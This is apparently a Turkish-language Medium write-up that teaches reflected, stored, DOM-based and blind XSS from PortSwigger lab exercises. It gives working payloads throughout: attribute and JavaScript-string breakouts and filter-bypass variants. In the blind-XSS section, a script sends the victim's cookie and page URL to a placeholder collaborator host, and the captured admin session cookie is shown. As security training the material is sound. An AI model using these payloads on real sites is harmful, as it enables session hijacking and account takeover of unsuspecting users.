# Bir Saldırganın Not Defteri

- **Source URL:** https://medium.com/@buraktekcan2005/xss-enjeksiyondan-k%C3%B6r-ata%C4%9Fa-bir-sald%C4%B1rgan%C4%B1n-not-defteri-461c4ac048e0?source=rss------bug_bounty-5
- **Fetched from:** https://medium.com/feed/@buraktekcan2005
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:**  (id 13794)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
### XSS Nedir?

Web uygulaması kullanıcıdan veri alır, bunu işler ve sayfaya yazar. Sorun şu: bu veri güvenilir mi? Eğer uygulama kullanıcıdan gelen veriyi olduğu gibi HTML’e yazıyorsa, saldırgan oraya meşru metin yerine JavaScript kodu gömer. Browser bunu kod olarak görür ve çalıştırır.

İşte XSS bu. Cross-Site Scripting. Başkasının sitesinde, başkasının tarayıcısında, senin kodun çalışıyor.

Peki bu ne anlama geliyor pratikte? Cookie çalmak, oturum ele geçirmek, kurbanın tarayıcısını dışarıya veri gönderir hale getirmek, sahte form göstermek. alert(1) göstermek değil bunlar — o sadece zafiyetin var olduğunu ispatlayan işaret fişeği.

Neden bu kadar yaygın? Çünkü her input bir potansiyel injection noktası. Arama kutusu, yorum alanı, kullanıcı adı, URL parametresi, HTTP header — hepsi. Uygulama bunlardan birini encode etmeyi unutursa kapı açılıyor.

### Üç XSS Tipi — Mimari Fark Nerede?

Aynı isim, üç farklı model. Fark şurada: *zararlı JavaScript nereye yazılıyor, kim çalıştırıyor, ne zaman?*

**Reflected XSS** tek seferlik ve anlık. Saldırgan zararlı bir URL hazırlar, kurban tıklar, sunucu isteği olduğu gibi HTML’e yansıtır, browser çalıştırır. Link kapanınca tehdit biter.

**Stored XSS** kalıcı. Payload veritabanına yazılır — yorum, kullanıcı adı, profil açıklaması. O sayfayı açan herkes her seferinde tetikler. Saldırgan çoktan gitmiştir.

**DOM-Based XSS** en sessiz olanı. Payload sunucuya hiç gitmez. URL’deki # kısmı sunucuya iletilmez ama sayfa JavaScript'i onu okuyup innerHTML'e yazarsa tehdit tamamen istemci tarafında oluşur. Sunucu log'larına düşmez, WAF göremez.

### Reflected XSS — Lab Notlarım

İlk Apprentice labını açtığımda arama kutusuna test yazdım ve Burp Proxy'de yanıtı inceledim. Response'ta şunu gördüm:

\<p>Arama sonuçları: test\</p>

Encode yok. Değer ham haliyle HTML’e yazılıyor. Burp Repeater’a geçip şunu gönderdim:

GET /search?q=\<script>alert(document.domain)\</script>

Yanıtta aynen şu vardı:

\<p>Arama sonuçları: \<script>alert(document.domain)\</script>\</p>

Browser bunu gördü ve çalıştırdı. alert(1) yerine document.domain kullandım çünkü hangi domain'de çalıştığını görmek etkiyi somutlaştırıyor — bu zafiyetin gerçek olduğunu ispatlıyor.

### Stored XSS — Kalıcı Silah

Reflected XSS’te kurbanın linke tıklaması gerekiyordu. Stored’da öyle bir şart yok. Payload bir kez yazılıyor, sonra o sayfayı kim açarsa açsın tetikleniyor. Saldırgan çoktan oturumu kapatmış, ama kodu hâlâ çalışıyor.

Lab’da bir blog yorum formu vardı. Name, email, yorum alanları. Name alanına şunu yazdım:

\<script>alert(document.cookie)\</script>

Submit ettim. Sunucu bunu veritabanına kaydetti. Sonra yorum sayfasını açtım — payload çalıştı. Sayfayı kapattım, tekrar açtım — yine çalıştı. Başka bir tarayıcıdan açtım — orada da çalıştı.

Fark burada. Reflected’da bir kişiyi hedef alıyorsun. Stored’da o sayfayı açan herkesi.

Gerçek dünyada bu ne anlama geliyor? Admin panelindeki bir yorum listesine stored XSS gömdüysen, admin sayfayı açtığı anda onun oturumunu çalabilirsin. Kurbanın bir şeye tıklaması bile gerekmiyor.

### DOM-Based XSS — Sunucu Yok, Tehdit Var

Bu labda ilk şaşırdığım an şuydu: isteği Burp’te yakaladım, sunucuya giden trafikte payload yoktu. Ama XSS yine de tetiklendi.

Sayfa kaynağını okudum. Şunu gördüm:

var search = location.hash.slice(1);

document.getElementById('results').innerHTML = search;

URL’deki # sonrası kısım sunucuya iletilmiyor — bu HTTP'nin bir kuralı. Ama sayfa JavaScript'i o kısmı okuyup innerHTML'e yazıyor. Şu URL'yi adres çubuğuna yazdım:

https://target.com/page#\<img src=x onerror=alert(1)>

Sunucuya giden istek temizdi. Log’a düşen şey normaldi. WAF hiçbir şey görmedi. Ama browser location.hash'i okuydu, innerHTML'e yazdı, onerror tetiklendi.

DOM-Based XSS’i tehlikeli yapan tam da bu: saldırı tamamen istemci tarafında gerçekleşiyor. Sunucu taraflı hiçbir kontrol onu yakalayamaz.

Kaynak kodda şunları gördüğünde dur ve incele — bunlar DOM sink’leri:

innerHTML, outerHTML, document.write()

eval(), setTimeout(string), location.href

### Context’e Göre Payload

Practitioner lablarına geçince ilk çarptığım duvar şuydu: aynı payload artık çalışmıyordu. Nedeni basitti — değer farklı bir yere yazılıyordu. Context değişmişti.

Payload göndermeden önce şu soruyu sormak gerekiyor: *değerim HTML’in neresine düşüyor?*

**HTML body context.** Değer doğrudan tag’ler arasına yazılıyor:

\<p>Arama: DEĞER\</p>

Burada klasik \<script> veya event handler taşıyan taglar çalışır:

\<script>alert(1)\</script>

\<img src=x onerror=alert(1)>

\<svg onload=alert(1)>

**Attribute context.** Değer bir attribute’un içine yazılıyor:

\<input value="DEĞER">

Burada \<script> işe yaramaz. Önce tırnak kapatmak gerekiyor:

" onmouseover="alert(1)

" autofocus onfocus="alert(1)

Sonuçta HTML şöyle görünüyor:

\<input value="" onmouseover="alert(1)">

**JavaScript string context.** Değer doğrudan bir script bloğuna yazılıyor:

var search = 'DEĞER';

Burada string’den çıkmak gerekiyor:

'; alert(1); //

Sonuçta kod şöyle görünüyor:

var search = ''; alert(1); //';

Her context için farklı düşünmek gerekiyor. Payload seçmeden önce HTML kaynağını okumak şart.

### WAF Bypass — Filtreler Neden Yetersiz Kalır

Bir labda \<script> gönderdiğimde 403 aldım. Sunucu script kelimesini engelliyordu. İlk aklıma gelen doğrudan bypass denemekten ziyade, filtrenin tam olarak neyi engellediğini anlamaktı.

Burp Intruder’a geçtim. PortSwigger’ın yayımladığı XSS tag listesini wordlist olarak yükledim, tüm tagları sistematik denedim. \<script> 403 veriyordu, \<svg> 200 veriyordu. Oradan devam ettim:

\<svg onload=alert(1)>

Çalıştı. Sunucu script kelimesini arıyordu, svg'yi görmüyordu.

Bu kara liste mantığının temel kırılganlığı. HTML’de onlarca event handler, onlarca tag var. Hepsini engellemek mümkün değil. Biri kaçırdığında kapı açılıyor.

Başka bypass teknikleri:

\<ScRiPt>alert(1)\</ScRiPt>         — büyük/küçük harf karıştırma

\<img src="x" onerror="alert(1)"> — attribute arasına satır sonu

\<img/src="x"/onerror=alert(1)> — boşluk yerine /

\<a href="javascript:alert(1)"> — javascript URI

javascript:alert(1) — HTML entity encoding

WAF kara liste çalıştırıyorsa bu tekniklerden biri genellikle geçiyor. Gerçek savunma allowlist, output encoding ve CSP.

### Blind XSS — Göremediğin Ateş

Bu noktaya kadar her şey görünürdü. Payload gönderiyordum, kendi tarayıcımda tetikleniyordu, görüyordum.

Blind XSS farklı. Payload’ı yazıyorsun ama tetiklenmeyi göremiyorsun. Çünkü injection noktası ile tetiklenme noktası ayrı. Sen feedback formuna yazıyorsun, payload admin panelinde çalışıyor. Sen destek talebi gönderiyorsun, payload müşteri hizmetleri ekranında çalışıyor. Senin tarayıcında hiçbir şey olmuyor.

Bu yüzden alert(1) burada işe yaramıyor. Payload, kurbanın tarayıcısından senin kontrol ettiğin bir sunucuya HTTP isteği atmalı. Bunu anlamak için out-of-band sinyal gerekiyor.

Lab’da Burp Collaborator kullandım. Collaborator sana benzersiz bir URL veriyor — o URL’ye gelen her isteği kaydediyor. Payload şuydu:

\<script>

var i = new Image();

i.src = 'https://COLLABORATOR-URL/?c=' + encodeURIComponent(document.cookie)

+ '&u=' + encodeURIComponent(location.href);

\</script>

Bunu feedback formuna gönderdim. Sayfada hiçbir şey olmadı. Beklemeye başladım.

Bir süre sonra Collaborator’da şu geldi:

GET /?c=session%3Dabc123xyz&u=https%3A%2F%2Ftarget.com%2Fadmin%2Ffeedback

Admin sayfayı açmıştı. Payload çalışmıştı. Admin’in session cookie’si ve admin panelinin URL’si elimdeydi.

Blind XSS’i tehlikeli yapan tam da bu. Normal test yapan biri bunu hiç göremez — kendi ekranında hiçbir şey olmaz. Ama arka tarafta admin oturumu ele geçirilmiş olabilir. Güvenlik ekiplerinin en çok gözden kaçırdığı saldırı türlerinden biri bu yüzden.

*Tüm testler PortSwigger Web Security Academy lab ortamında yapılmıştır.*
